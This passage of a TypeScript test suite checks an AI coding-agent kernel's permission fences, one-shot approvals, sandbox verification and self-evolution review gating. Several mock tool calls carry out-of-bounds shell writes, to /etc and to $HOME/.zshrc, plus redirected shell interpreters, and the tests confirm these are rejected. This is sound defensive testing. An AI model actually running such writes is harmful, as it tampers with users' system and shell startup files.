        return completedReview(db, proposal, "fix needed", [{ id: "B1", severity: "blocker", file: "assistant/src/agent/core/sample.ts", issue: "fix bug A", evidence: "sample === 2" }]);
      },
    });

    const start1 = runner.startDirectProposal({
      title: "No-op revision short-circuit",
      summary: "Test same headSha short-circuit",
      rationale: "Avoid wasting verify/review on unchanged HEAD",
      targetFiles: ["assistant/src/agent/core/sample.ts"],
    });
    expect(start1.started).toBe(true);
    const res1 = await start1.completion!;
    expect(res1.proposal?.status).toBe("needs_attention");
    expect(res1.proposal?.attentionCode).toBe("revision_no_change");
    expect(implCalls).toBe(2);
    expect(verifySpyCount).toBe(1); // NEVER re-verified unchanged HEAD!
    expect(reviewCalls).toBe(1);    // NEVER re-reviewed unchanged HEAD!
    expect(res1.error).toContain("补丁指纹未变");

    // Verify audit event records actor="system" (NOT falsely "user") and phase span recorded error!
    const events = db.listAuditEvents(50);
    const attnEv = events.find((e) => e.eventType === "evolution.needs_attention" && (e.payload as { proposalId?: string }).proposalId === start1.proposal!.id);
    expect(attnEv?.actor).toBe("system");

    traceStore.flush();
    const traceDb = new Database(path.join(dataDir, "trace", "trace.sqlite"), { readonly: true });
    cleanups.push(() => traceDb.close());
    const spans = traceDb.query<{ name: string; status: string; error_code: string | null }, [string]>(
      "SELECT name, status, error_code FROM trace_spans WHERE task_id = ?",
    ).all(start1.proposal!.id);
    expect(spans.some((s) => s.name === "evolution.review" && s.status === "error")).toBe(true);

    // Case 2 (D03): Empty commit changes headSha while patchSha256 is identical -> STILL short-circuits!
    verifySpyCount = 0;
    reviewCalls = 0;
    const runnerEmptyCommit = new AutoEvolutionRunner({
      db,
      selfEvolution,
      dreamingService: fakeDreaming as unknown as ConstructorParameters<typeof AutoEvolutionRunner>[0]["dreamingService"],
      acpCapabilityStore: fakeRoster as unknown as ConstructorParameters<typeof AutoEvolutionRunner>[0]["acpCapabilityStore"],
      traceStore,
      implementerRunner: async (_proposal, wtPath, opts) => {
        if (!opts?.feedback) {
          fs.writeFileSync(path.join(wtPath, "assistant/src/agent/core/sample.ts"), "export const sample = 3;\n", "utf8");
          runGit(wtPath, ["add", "."]);
          runGit(wtPath, ["commit", "-m", "feat: pass"]);
        } else {
          runGit(wtPath, ["commit", "--allow-empty", "-m", "chore: empty revision"]);
        }
        return { ok: true, summary: "done" };
      },
      reviewerRunner: async (proposal) => {
        reviewCalls += 1;
        return completedReview(db, proposal, "fix needed", [{ id: "B2", severity: "blocker", file: "assistant/src/agent/core/sample.ts", issue: "fix bug B", evidence: "sample === 3" }]);
      },
    });
    const start2 = runnerEmptyCommit.startDirectProposal({
      title: "Empty commit short-circuit",
      summary: "Test identical patchSha256 short-circuit",
      rationale: "Empty commits must not waste verify/review",
      targetFiles: ["assistant/src/agent/core/sample.ts"],
    });
    const res2 = await start2.completion!;
    expect(res2.proposal?.status).toBe("needs_attention");
    expect(res2.proposal?.attentionCode).toBe("revision_no_change");
    expect(verifySpyCount).toBe(1);
    expect(reviewCalls).toBe(1);

    // Case 3: Reviewer returning ok:false alongside verdict:"approved" MUST NEVER enter requestMergeApproval!
    const runnerBadReview = new AutoEvolutionRunner({
      db,
      selfEvolution,
      dreamingService: fakeDreaming as unknown as ConstructorParameters<typeof AutoEvolutionRunner>[0]["dreamingService"],
      acpCapabilityStore: fakeRoster as unknown as ConstructorParameters<typeof AutoEvolutionRunner>[0]["acpCapabilityStore"],
      traceStore,
      implementerRunner: async (_proposal, wtPath) => {
        fs.writeFileSync(path.join(wtPath, "assistant/src/agent/core/sample.ts"), "export const sample = 4;\n", "utf8");
        runGit(wtPath, ["add", "."]);
        runGit(wtPath, ["commit", "-m", "feat: pass 4"]);
        return { ok: true, summary: "done" };
      },
      reviewerRunner: async () => ({
        ok: false,
        verdict: "approved",
        summary: "failed reviewer mistakenly set approved",
        findings: [],
      }),
    });
    const start3 = runnerBadReview.startDirectProposal({
      title: "Guard broken approved review",
      summary: "Never approve when ok=false",
      rationale: "Prevent false approval gating",
      targetFiles: ["assistant/src/agent/core/sample.ts"],
    });
    const res3 = await start3.completion!;
    expect(res3.proposal?.status).toBe("needs_attention");
    expect(res3.proposal?.approvalId).toBeNull();
  });

  test("reduceExecutionOutcome maps every outcome kind consistently across DB, session, and trace", () => {
    expect(reduceExecutionOutcome({ kind: "succeeded" })).toMatchObject({ attemptStatus: "completed", sessionStatus: "completed", traceStatus: "ok" });
    expect(reduceExecutionOutcome({ kind: "blocked", reason: "approval_expired", detail: "expired" })).toMatchObject({ attemptStatus: "paused", sessionStatus: "paused", traceStatus: "error" });
    expect(reduceExecutionOutcome({ kind: "failed", reason: "boom", retryable: false })).toMatchObject({ attemptStatus: "failed", sessionStatus: "paused", traceStatus: "error" });
    expect(reduceExecutionOutcome({ kind: "cancelled", reason: "superseded" })).toMatchObject({ attemptStatus: "superseded", sessionStatus: "cancelled", traceStatus: "aborted" });
    expect(deriveAcpExecutionOutcome({
      taskId: "w1",
      attemptId: "a1",
      taskRevision: 1,
      stopReason: "end_turn",
      cancelled: false,
      permissionExpiredCount: 1,
      permissionDeniedCount: 0,
      lastPermissionFailure: { kind: "expired", toolTitle: "find ...", approvalId: "apr_1" },
      changedFiles: [],
      toolSucceededCount: 0,
      toolFailedCount: 1,
      finalMessageText: "",
    })).toMatchObject({ kind: "blocked", reason: "approval_expired", approvalId: "apr_1" });
    // Ensure PermissionPolicyStore remains untouched/importable from kernel
    expect(typeof PermissionPolicyStore).toBe("function");
  });

  test("B1 regression: permission deny/expiry NEVER falsely completes via refusal prose, earlier read-only approval, pending-only tool, or failed edit locations", async () => {
    const root = makeTempDir("pa-b1-");
    const repo = createTempGitRepo("pa-b1-repo-");
    const logFile = path.join(root, "acp-b1.log");
    const mockBin = createPhase1MockAcpBinary(root, logFile);
    const db = new KernelDatabase({ dataDir: path.join(root, "data"), migrationsDir: MIGRATIONS_DIR });
    cleanups.push(() => db.close());
    const ledger = new SideEffectLedger(db);
    const policy = new PermissionPolicyManager(db, "strict");
    policy.addRule({ decision: "deny", pattern: "acp:execute:bun:test" });

    const executor = new AcpExecutor(
      { agentId: "agy", binaryPath: mockBin, mode: "accept-edits", worktreeIsolation: false },
      { ledger, approvalTtlMs: 80 },
      undefined,
      policy,
    );
    cleanups.push(() => executor.dispose());

    const mkWs = (title: string) =>
      db.createSession({ kind: "work", title, channel: "work", dataClass: "personal", taskSpecJson: "{}" });

    // 1. Persistent deny + refusal prose -> MUST be blocked: permission_denied (never succeeded)
    const r1 = await executor.execute({
      workSession: mkWs("B1-deny-prose"),
      prompt: `P1_SCENARIO:${JSON.stringify({
        steps: [{ stepId: "deny1", emitToolCall: true, toolCall: { toolCallId: "d1", title: "bun test", kind: "execute", rawInput: { command: "bun test" } } }],
        finalText: "没有权限，没能执行测试。",
      })}`,
      dataClass: "personal",
      cwd: repo,
      worktreePath: repo,
    });
    expect(r1.outcome?.kind).toBe("blocked");
    if (r1.outcome?.kind === "blocked") expect(r1.outcome.reason).toBe("permission_denied");

    // 2. Persistent deny + pending-only tool (no tool_call_update) -> tool stays rejected, outcome blocked
    const r2 = await executor.execute({
      workSession: mkWs("B1-pending-only"),
      prompt: `P1_SCENARIO:${JSON.stringify({
        steps: [{ stepId: "deny2", emitToolCall: true, skipToolUpdate: true, toolCall: { toolCallId: "d2", title: "bun test", kind: "execute", rawInput: { command: "bun test" } } }],
        finalText: "已完成检查",
      })}`,
      dataClass: "personal",
      cwd: repo,
      worktreePath: repo,
    });
    expect(r2.outcome?.kind).toBe("blocked");
    expect(r2.toolExecutions.length).toBeGreaterThanOrEqual(1);
    expect(r2.toolExecutions[0]?.status).toBe("rejected");

    // 3. Prior read-only approval followed by edit approval expiry + prose -> MUST be blocked: approval_expired
    const r3 = await executor.execute({
      workSession: mkWs("B1-ro-then-expire"),
      prompt: `P1_SCENARIO:${JSON.stringify({
        steps: [
          { stepId: "ro_first", emitToolCall: true, toolCall: { toolCallId: "ro1", title: "git status", kind: "execute", rawInput: { command: "git status --short" } } },
          { stepId: "edit_exp", emitToolCall: true, toolCall: { toolCallId: "ed1", title: "edit sample.ts", name: "edit_file", kind: "edit", locations: [{ path: path.join(repo, "assistant/src/agent/core/sample.ts") }] } },
        ],
        finalText: "由于编辑审批超时，本次未能完成修改。",
      })}`,
      dataClass: "personal",
      cwd: repo,
      worktreePath: repo,
    });
    expect(r3.outcome?.kind).toBe("blocked");
    if (r3.outcome?.kind === "blocked") expect(r3.outcome.reason).toBe("approval_expired");
    // 4. Failed edit carrying `locations` MUST NOT pollute changedFiles!
    expect(r3.changedFiles ?? []).toEqual([]);
  });

  test.each(["expired", "rejected"] as const)("same-turn %s cannot retry or recover through another completed edit", async (decision) => {
    const root = makeTempDir("pa-evo-retry-");
    const repo = createTempGitRepo("pa-evo-retry-repo-");
    const log = path.join(root, "requests.log");
    const db = new KernelDatabase({ dataDir: path.join(root, "data"), migrationsDir: MIGRATIONS_DIR });
    const ledger = new SideEffectLedger(db);
    const executor = new AcpExecutor({ agentId: "agy", binaryPath: createPhase1MockAcpBinary(root, log), worktreeIsolation: false },
      { ledger, approvalTtlMs: 1000 }, undefined, new PermissionPolicyManager(db, "balanced"));
    cleanups.push(() => db.close(), () => executor.dispose());
    const workSession = db.createSession({ kind: "work", title: "repeat", channel: "work", dataClass: "personal", taskSpecJson: "{}" });
    const steps = ["first", "repeat"].map(stepId => ({
      stepId, emitToolCall: true, toolCall: { toolCallId: stepId, kind: "execute", rawInput: { command: "git push origin main" } },
    }));
    const edit = { stepId: "other", emitToolCall: true,
      toolCall: { toolCallId: "other", kind: "edit", name: "edit_file", rawInput: { path: "sample.ts" } } };
    const run = executor.execute({ workSession, cwd: repo, worktreePath: repo, dataClass: "personal",
      prompt: "P1_SCENARIO:" + JSON.stringify({ steps: [...steps, edit] }) });
    const approval = await waitFor(() => ledger.listApprovals("pending")[0]);
    expect(executor.resolvePermission(approval.id, decision)).toBe(true);
    const result = await run;
    expect(ledger.listApprovals().filter(a => a.sessionId === workSession.id)).toHaveLength(1);
    expect(result.toolExecutions[1]?.permissionMode).toBe("host_policy");
    expect(result.toolExecutions[2]).toMatchObject({ sideEffect: true, status: "completed" });
    expect(result.outcome).toMatchObject({ kind: "blocked", approvalId: approval.id,
      reason: decision === "expired" ? "approval_expired" : "permission_denied" });
    const replies = fs.readFileSync(log, "utf8").trim().split("\n").map(line => JSON.parse(line));
    expect(replies.find(e => e.stepId === "repeat")?.chosen).toBe("reject_once");
  });

  test("B2 & B3 regression: complex shell never bypasses deny/red-lines/redirect fences; ask/non-git/unsandboxed boundaries are never falsely verified", async () => {
    const root = makeTempDir("pa-b2b3-");
    const repo = createTempGitRepo("pa-b2b3-repo-");
    const plainDir = makeTempDir("pa-b2b3-plain-");
    const logFile = path.join(root, "acp-b2b3.log");
    const modesFile = path.join(root, "modes.json");
    const mockBin = createPhase1MockAcpBinary(root, logFile, modesFile);

    // B2 static checks: redirected git checkout & shell interpreters MUST be hard_red_line
    expect(classifyAcpShellRisk("git checkout -- sample.ts > /tmp/check.log").level).toBe("hard_red_line");
    expect(classifyAcpShellRisk("bash -c 'echo hi' > /tmp/out.log").level).toBe("hard_red_line");

    const db = new KernelDatabase({ dataDir: path.join(root, "data"), migrationsDir: MIGRATIONS_DIR });
    cleanups.push(() => db.close());
    const ledger = new SideEffectLedger(db);
    const policy = new PermissionPolicyManager(db, "balanced");
    policy.addRule({ decision: "deny", pattern: "acp:execute:bun:test" });

    // Verified isolated Codex (`workspace-write` from availableModes + git repo)
    fs.writeFileSync(modesFile, JSON.stringify({
      modes: { currentModeId: "agent", availableModes: [{ id: "read-only" }, { id: "workspace-write" }, { id: "agent" }] },
    }));
    const isoExec = new AcpExecutor(
      { agentId: "codex", binaryPath: mockBin, mode: "accept-edits", worktreeIsolation: false },
      { ledger, approvalTtlMs: 70 },
      undefined,
      policy,
    );
    cleanups.push(() => isoExec.dispose());

    const wsIso = db.createSession({ kind: "work", title: "B2-iso", channel: "work", dataClass: "personal", taskSpecJson: "{}" });
    const isoRes = await isoExec.execute({
      workSession: wsIso,
      prompt: `P1_SCENARIO:${JSON.stringify({
        steps: [
          { stepId: "deny_redir", emitToolCall: true, toolCall: { toolCallId: "b2_1", title: "bun test redir", kind: "execute", rawInput: { command: "bun test > /tmp/report.log" } } },
          { stepId: "deny_subshell", emitToolCall: true, toolCall: { toolCallId: "b2_2", title: "bun test sub", kind: "execute", rawInput: { command: "(env FOO=1 bun test > /tmp/report2.log)" } } },
          { stepId: "checkout_redir", emitToolCall: true, toolCall: { toolCallId: "b2_3", title: "git checkout redir", kind: "execute", rawInput: { command: "git checkout -- sample.ts > /tmp/check.log" } } },
          { stepId: "outside_redir", emitToolCall: true, toolCall: { toolCallId: "b2_4", title: "outside redir", kind: "execute", rawInput: { command: "echo hi>/etc/evil-test" } } },
          { stepId: "var_redir", emitToolCall: true, toolCall: { toolCallId: "b2_5", title: "var redir", kind: "execute", rawInput: { command: "echo hi > $HOME/.zshrc" } } },
        ],
      })}`,
      dataClass: "personal",
      cwd: repo,
      worktreePath: repo,
      executionModeIntent: "workspace_write",
    });
    expect(isoRes.executionBoundary?.verified).toBe(true);
    const isoLogs = fs.readFileSync(logFile, "utf8").trim().split("\n").map((l) => JSON.parse(l) as { event: string; stepId?: string; chosen?: string });
    const isoReplies = Object.fromEntries(isoLogs.filter((e) => e.event === "perm_reply").map((e) => [e.stepId!, e.chosen!]));
    expect(isoReplies.deny_redir).toBe("reject_once");
    expect(isoReplies.deny_subshell).toBe("reject_once");
    expect(isoReplies.checkout_redir).toBe("cancelled");
    expect(isoReplies.outside_redir).toBe("reject_once");
    expect(isoReplies.var_redir).toBe("reject_once");

    // B3.1: `ask`-only mode MUST NOT verify `readonly` boundary
    fs.writeFileSync(modesFile, JSON.stringify({
      modes: { currentModeId: "ask", availableModes: [{ id: "ask" }] },
    }));
    const askFail = await isoExec.execute({
      workSession: db.createSession({ kind: "work", title: "B3-ask", channel: "work", dataClass: "personal", taskSpecJson: "{}" }),
      prompt: `P1_SCENARIO:${JSON.stringify({ steps: [] })}`,
      dataClass: "personal",
      cwd: repo,
      worktreePath: repo,
      executionModeIntent: "readonly",
      requireVerifiedBoundary: true,
    });
    expect(askFail.outcome?.kind).toBe("blocked");
    if (askFail.outcome?.kind === "blocked") expect(askFail.outcome.reason).toBe("isolation_unavailable");

    // B3.2: `readonly` MUST block edit & non-readonly shell BEFORE dangerouslySkipPermissions!
    fs.writeFileSync(modesFile, JSON.stringify({
      modes: { currentModeId: "read-only", availableModes: [{ id: "read-only" }, { id: "workspace-write" }] },
    }));
    const roSkipExec = new AcpExecutor(
      { agentId: "codex", binaryPath: mockBin, mode: "accept-edits", worktreeIsolation: false, dangerouslySkipPermissions: true },
      { ledger, approvalTtlMs: 70 },
      undefined,
      policy,
    );
    cleanups.push(() => roSkipExec.dispose());
    const roLogStart = fs.readFileSync(logFile, "utf8").trim().split("\n").length;
    const roRes = await roSkipExec.execute({
      workSession: db.createSession({ kind: "work", title: "B3-ro-skip", channel: "work", dataClass: "personal", taskSpecJson: "{}" }),
      prompt: `P1_SCENARIO:${JSON.stringify({
        steps: [
          { stepId: "ro_ok", emitToolCall: true, toolCall: { toolCallId: "ro_ok", title: "git status", kind: "execute", rawInput: { command: "git status --short" } } },
          { stepId: "ro_edit", emitToolCall: true, toolCall: { toolCallId: "ro_ed", title: "edit", name: "edit_file", kind: "edit", locations: [{ path: path.join(repo, "assistant/src/agent/core/sample.ts") }] } },
        ],
      })}`,
      dataClass: "personal",
      cwd: repo,
      worktreePath: repo,
      executionModeIntent: "readonly",
      requireVerifiedBoundary: true,
    });
    expect(roRes.executionBoundary?.verified).toBe(true);
    const roLogs = fs.readFileSync(logFile, "utf8").trim().split("\n").slice(roLogStart).map((l) => JSON.parse(l) as { event: string; stepId?: string; chosen?: string });
    const roReplies = Object.fromEntries(roLogs.filter((e) => e.event === "perm_reply").map((e) => [e.stepId!, e.chosen!]));
    expect(roReplies.ro_ok).toBe("allow_once");
    expect(roReplies.ro_edit).toBe("reject_once");

    // B3.3: Plain non-git dir as worktreePath -> host / unverified!
    const plainRes = await isoExec.execute({
      workSession: db.createSession({ kind: "work", title: "B3-plain", channel: "work", dataClass: "personal", taskSpecJson: "{}" }),
      prompt: `P1_SCENARIO:${JSON.stringify({ steps: [] })}`,
      dataClass: "personal",
      cwd: plainDir,
      worktreePath: plainDir,
      executionModeIntent: "workspace_write",
    });
    expect(plainRes.outcome).toMatchObject({ kind: "blocked", reason: "isolation_unavailable" });

    // B3.4: Preset without `--sandbox` flag (`claude_code`) + non-sandbox mode (`accept-edits`) -> sandboxed=false, verified=false!
    fs.writeFileSync(modesFile, JSON.stringify({
      modes: { currentModeId: "accept-edits", availableModes: [{ id: "accept-edits" }, { id: "default" }] },
    }));
    const claudeExec = new AcpExecutor(
      { agentId: "claude_code", binaryPath: mockBin, mode: "accept-edits", sandbox: true, worktreeIsolation: false },
      { ledger, approvalTtlMs: 70 },
      undefined,
      policy,
    );
    cleanups.push(() => claudeExec.dispose());
    const claudeRes = await claudeExec.execute({
      workSession: db.createSession({ kind: "work", title: "B3-claude", channel: "work", dataClass: "personal", taskSpecJson: "{}" }),
      prompt: `P1_SCENARIO:${JSON.stringify({ steps: [] })}`,
      dataClass: "personal",
      cwd: repo,
      worktreePath: repo,
      executionModeIntent: "workspace_write",
    });
    expect(claudeRes.outcome).toMatchObject({ kind: "blocked", reason: "isolation_unavailable" });
  });

  test("B4 & B5 regression: single approval is one-shot exact action (never widens family or red-lines), early approval auto-continues without stranding, and unresponsive cancel releases fast", async () => {
    const root = makeTempDir("pa-b4b5-");
    const repo = createTempGitRepo("pa-b4b5-repo-");
    const logFile = path.join(root, "acp-b4b5.log");
    const mockBin = createPhase1MockAcpBinary(root, logFile);
    const dataDir = path.join(root, "data");

    const app = bootstrapAssistant(
      { ...loadConfig(["--data-dir", dataDir, "--port", "0", "--provider", "mock"], {}), migrationsDir: MIGRATIONS_DIR },
      { secretStore: new LocalFileSecretStore(dataDir), disableBackgroundTimers: true, env: { ...process.env, AGY_BIN: mockBin } },
    );
    cleanups.push(async () => { await app.workSessions.quiesce().catch(() => undefined); app.shutdown(); });
    const base = app.server!.url.replace(/\/+$/, "");
    app.executorRouter.updateSettings({ codingExecutor: "acp", acpAgentId: "agy", acpMode: "accept-edits", acpWorktreeIsolation: false });
    app.permissionPolicy.setProfile("balanced");

    // B4: Single approval on `git push origin feat-a` MUST grant ONLY one-shot exact action,
    // NEVER widening to `git push origin feat-b` and NEVER allowing red-line session family keys!
    app.executorRouter.acpExecutor.grantSessionApprovalKey("ws_redline_guard", "execute:git:push");
    const pushScenario = {
      exitEmptyOnCancel: true,
      steps: [
        { stepId: "push_a", emitToolCall: true, toolCall: { toolCallId: "pa1", title: "git push origin feat-a", kind: "execute", rawInput: { command: "git push origin feat-a" } } },
        { stepId: "push_b", emitToolCall: true, toolCall: { toolCallId: "pb1", title: "git push origin feat-b", kind: "execute", rawInput: { command: "git push origin feat-b" } } },
      ],
      finalText: "both-pushed",
    };
    const wsPush = app.workSessions.spawnWorkSession({
      title: "B4 One-Shot Scope",
      goal: `P1_SCENARIO:${JSON.stringify(pushScenario)}`,
      profile: "coding",
      executor: "agy",
      acpAgentId: "agy",
      cwd: repo,
      worktreePath: repo,
      backgroundApprovalPolicy: "pause_and_release",
    });
    await wsPush.completion;
    const pausedPush = app.workSessions.getWorkSessionDetail(wsPush.workSession.id);
    expect(pausedPush.session.status).toBe("paused");
    const firstApprovalId = pausedPush.spec.pendingApprovalId!;
    expect(firstApprovalId).toBeTruthy();

    // Approve WITHOUT allowSimilar (single approval): `push_a` executes ONCE, then `push_b` MUST still pause for a new approval!
    const approvePushA = await fetch(`${base}/api/inbox/${firstApprovalId}/approve`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({}),
    });
    expect(approvePushA.status).toBe(200);

    const pausedForPushB = await waitFor(() => {
      const d = app.workSessions.getWorkSessionDetail(wsPush.workSession.id);
      return d.session.status === "paused" && d.spec.pendingApprovalId && d.spec.pendingApprovalId !== firstApprovalId ? d : null;
    });
    expect(pausedForPushB.spec.pendingApprovalId).not.toBe(firstApprovalId);
    const pushLogs = fs.readFileSync(logFile, "utf8").trim().split("\n").map((l) => JSON.parse(l) as { event: string; stepId?: string; chosen?: string });
    expect(pushLogs.some((e) => e.event === "perm_reply" && e.stepId === "push_a" && e.chosen === "allow_once")).toBe(true);
    expect(pushLogs.filter((e) => e.event === "perm_reply" && e.stepId === "push_b").every((e) => e.chosen === "cancelled")).toBe(true);

    // B5.1: Early-approval race — user approves WHILE worker is still `active` (during delayed prompt release)
    // -> MUST NOT strand in `paused`, MUST auto-continue and reach `completed`!
    const earlyScenario = {
      exitEmptyOnCancel: true,
      delayPromptReturnMs: 350,
      steps: [
        { stepId: "early_cmd", emitToolCall: true, toolCall: { toolCallId: "ec1", title: "remote push", kind: "execute", rawInput: { command: "git push origin b5-early-test" } } },
      ],
      finalText: "early-approval-completed",
    };
    const wsEarly = app.workSessions.spawnWorkSession({
      title: "B5 Early Approval Race",
      goal: `P1_SCENARIO:${JSON.stringify(earlyScenario)}`,
      profile: "coding",
      executor: "agy",
      acpAgentId: "agy",
      cwd: repo,
      worktreePath: repo,
      backgroundApprovalPolicy: "pause_and_release",
    });

    const earlyApproval = await waitFor(() =>
      app.toolGateway.ledger.listApprovals("pending").find((a) => a.sessionId === wsEarly.workSession.id),
    );
    // Confirm the worker is STILL active when approval arrives (exact B5 race window!).
    expect(app.db.getSession(wsEarly.workSession.id)?.status).toBe("active");
    const earlyApproveRes = await fetch(`${base}/api/inbox/${earlyApproval.id}/approve`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({}),
    });
    expect(earlyApproveRes.status).toBe(200);
    const earlyJson = await earlyApproveRes.json() as { resumedWorkSessionId?: string };
    expect(earlyJson.resumedWorkSessionId).toBe(wsEarly.workSession.id);

    const earlyDone = await waitFor(() => {
      const d = app.workSessions.getWorkSessionDetail(wsEarly.workSession.id);
      return d.session.status === "completed" ? d : null;
    });
    expect(earlyDone.spec.lastFinalMessageText).toBe("early-approval-completed");

    // B5.2: Unresponsive agent ignoring `session/cancel` still releases promptly (< 4s) via fallback close timer!
    const stuckStart = Date.now();
    const wsStuck = app.workSessions.spawnWorkSession({
      title: "B5 Unresponsive Cancel Release",
      goal: `P1_SCENARIO:${JSON.stringify({
        ignoreCancel: true,
        steps: [{ stepId: "stuck1", emitToolCall: true, toolCall: { toolCallId: "st1", title: "git push", kind: "execute", rawInput: { command: "git push origin stuck" } } }],
      })}`,
      profile: "coding",
      executor: "agy",
      acpAgentId: "agy",
      cwd: repo,
      worktreePath: repo,
      backgroundApprovalPolicy: "pause_and_release",
    });
    await wsStuck.completion;
    expect(Date.now() - stuckStart).toBeLessThan(4500);
    const stuckDetail = app.workSessions.getWorkSessionDetail(wsStuck.workSession.id);
    expect(stuckDetail.session.status).toBe("paused");
    expect(stuckDetail.spec.lastOutcome?.kind).toBe("blocked");
    if (stuckDetail.spec.lastOutcome?.kind === "blocked") {
      expect(stuckDetail.spec.lastOutcome.reason).toBe("approval_required");
    }
  });

  test("B6 & A1 regression: AutoEvolutionRunner preserves proposal/worktree/approval on approval_required, and review span marks invalid approved+findings as error", async () => {
    const root = makeTempDir("pa-b6a1-");
    const repo = createTempGitRepo("pa-b6a1-repo-");
    const dataDir = path.join(root, "data");
    fs.mkdirSync(dataDir, { recursive: true });

    const db = new KernelDatabase({ dataDir, migrationsDir: MIGRATIONS_DIR });
    cleanups.push(() => db.close());
    const traceStore = new TraceStore({ dataDir });
    cleanups.push(() => traceStore.close());
    const ledger = new SideEffectLedger(db);
    const selfEvolution = new SelfEvolutionService({
      dataDir,
      repoRoot: repo,
      db,
      ledger,
      verifyCommandRunner: async () => ({ ok: true, exitCode: 0, output: "verify ok", durationMs: 8 }),
    });
    const fakeDreaming = { getTraceStore: () => traceStore, enqueueTailNotice: () => undefined };
    const fakeRoster = {
      getRosterSnapshot: () => ({
        generatedAt: new Date().toISOString(),
        entries: [
          { agentId: "agy", ready: true, enabled: true, nodeId: "local", roleTag: "general_coding", stats: { totalRuns: 1, completedRuns: 1, reworkCount: 0 } },
          { agentId: "codex", ready: true, enabled: true, nodeId: "local", roleTag: "strict_review", stats: { totalRuns: 1, completedRuns: 1, reworkCount: 0 } },
        ],
      }),
    };

    // B6.1: Direct pipeline implementer pauses for approval_required -> proposal NOT rejected, worktree/branch/approval preserved!
    const liveApproval = ledger.createApproval({
      kind: "confirmation",
      sessionId: db.getOrCreatePrimaryBotSession().id,
      title: "ACP 权限审批 · implement step",
      summary: "等待人工审批",
      details: {},
      bindingHash: "b6_impl_hash",
    });
    const runnerBlockedImpl = new AutoEvolutionRunner({
      db,
      selfEvolution,
      dreamingService: fakeDreaming as unknown as ConstructorParameters<typeof AutoEvolutionRunner>[0]["dreamingService"],
      acpCapabilityStore: fakeRoster as unknown as ConstructorParameters<typeof AutoEvolutionRunner>[0]["acpCapabilityStore"],
      traceStore,
      implementerRunner: async () => ({
        ok: false,
        error: "等待人工审批",
        outcomeKind: "blocked",
        blockReason: "approval_required",
        pendingApprovalId: liveApproval.id,
        workSessionStatus: "paused",
      }),
      reviewerRunner: async () => ({ ok: true, verdict: "approved", summary: "ok", findings: [] }),
    });
    const startedBlocked = runnerBlockedImpl.startDirectProposal({
      title: "B6 Preserve Proposal on Approval",
      summary: "Keep worktree alive when waiting approval",
      rationale: "Avoid destroying worktree during approval_required",
      targetFiles: ["assistant/src/agent/core/sample.ts"],
    });
    expect(startedBlocked.started).toBe(true);
    const resBlocked = await startedBlocked.completion!;
    expect(resBlocked.proposal).toBeTruthy();
    expect(resBlocked.proposal!.status).toBe("implementing");
    expect(resBlocked.proposal!.worktreePath && fs.existsSync(resBlocked.proposal!.worktreePath)).toBe(true);
    expect(ledger.getApproval(liveApproval.id)?.status).toBe("pending");
    // Clean up preserved Proposal 1 so Proposal 2 can allocate its own isolated worktree in this test repo.
    selfEvolution.rejectProposal(resBlocked.proposal!.id, "test cleanup after verifying preservation", { actor: "user" });

    // B6.2: Dreaming pipeline reviewer pauses for approval_required -> proposal stays `reviewing` with worktree preserved!
    const liveReviewApproval = ledger.createApproval({
      kind: "confirmation",
      sessionId: db.getOrCreatePrimaryBotSession().id,
      title: "ACP 权限审批 · review step",
      summary: "等待人工审批",
      details: {},
      bindingHash: "b6_rev_hash",
    });
    const runnerBlockedRev = new AutoEvolutionRunner({
      db,
      selfEvolution,
      dreamingService: fakeDreaming as unknown as ConstructorParameters<typeof AutoEvolutionRunner>[0]["dreamingService"],
      acpCapabilityStore: fakeRoster as unknown as ConstructorParameters<typeof AutoEvolutionRunner>[0]["acpCapabilityStore"],
      traceStore,
      implementerRunner: async (_proposal, wtPath) => {
        fs.writeFileSync(path.join(wtPath, "assistant/src/agent/core/sample.ts"), "export const sample = 99;\n", "utf8");
        runGit(wtPath, ["add", "."]);
        runGit(wtPath, ["commit", "-m", "feat: b6 review pause"]);
        return { ok: true, summary: "done" };
      },
      reviewerRunner: async () => ({
        ok: false,
        verdict: "changes_requested",
        summary: "等待人工审批",
        findings: [],
        outcomeKind: "blocked",
        blockReason: "approval_required",
        pendingApprovalId: liveReviewApproval.id,
        workSessionStatus: "paused",
      }),
    });
    runnerBlockedRev.updateSettings({ enabled: true });
    const dreamRes = await runnerBlockedRev.processDreamReport({
      runId: "dream_b6_rev",
      startedAt: new Date().toISOString(),
      finishedAt: new Date().toISOString(),
      status: "completed",
      summary: "test",
      evolutionProposals: [{
        category: "agent_code_fix",
        title: "B6 Dream Reviewer Approval Pause",
        summary: "Keep verified worktree on reviewer approval pause",
        rationale: "Preserve review stage",
        suggestedFiles: ["assistant/src/agent/core/sample.ts"],
        evidenceRefs: ["trace:b6-rev"],
      }],
    } as unknown as Parameters<AutoEvolutionRunner["processDreamReport"]>[0]);
    expect(dreamRes.processed).toBe(true);
    expect(dreamRes.proposalId).toBeTruthy();
    const dreamProp = selfEvolution.getProposal(dreamRes.proposalId!);
    expect(dreamProp).toBeTruthy();
    expect(dreamProp!.status).toBe("reviewing");
    expect(dreamProp!.worktreePath && fs.existsSync(dreamProp!.worktreePath)).toBe(true);
    expect(ledger.getApproval(liveReviewApproval.id)?.status).toBe("pending");
    selfEvolution.rejectProposal(dreamProp!.id, "test cleanup after verifying reviewer preservation", { actor: "user" });

    // A1: Reviewer returning `verdict: "approved"` with non-empty findings MUST mark review span as `error`!
    const runnerA1 = new AutoEvolutionRunner({
      db,
      selfEvolution,
      dreamingService: fakeDreaming as unknown as ConstructorParameters<typeof AutoEvolutionRunner>[0]["dreamingService"],
      acpCapabilityStore: fakeRoster as unknown as ConstructorParameters<typeof AutoEvolutionRunner>[0]["acpCapabilityStore"],
      traceStore,
      maxReviewRevisions: 0,
      implementerRunner: async (_proposal, wtPath) => {
        fs.writeFileSync(path.join(wtPath, "assistant/src/agent/core/sample.ts"), "export const sample = 100;\n", "utf8");
        runGit(wtPath, ["add", "."]);
        runGit(wtPath, ["commit", "-m", "feat: a1 span check"]);
        return { ok: true, summary: "done" };
      },
      reviewerRunner: async (proposal) => ({ ...completedReview(db, proposal, "looks ok except one issue", [{ id: "B1", severity: "blocker", file: "assistant/src/agent/core/sample.ts", issue: "unaddressed regression", evidence: "sample === 100" }]), verdict: "approved" }),
    });
    const startA1 = runnerA1.startDirectProposal({
      title: "A1 Invalid Approval Span",
      summary: "Check span error code on approved with findings",
      rationale: "Span must match approval gate",
      targetFiles: ["assistant/src/agent/core/sample.ts"],
    });
    const resA1 = await startA1.completion!;
    expect(resA1.proposal?.status).toBe("needs_attention");
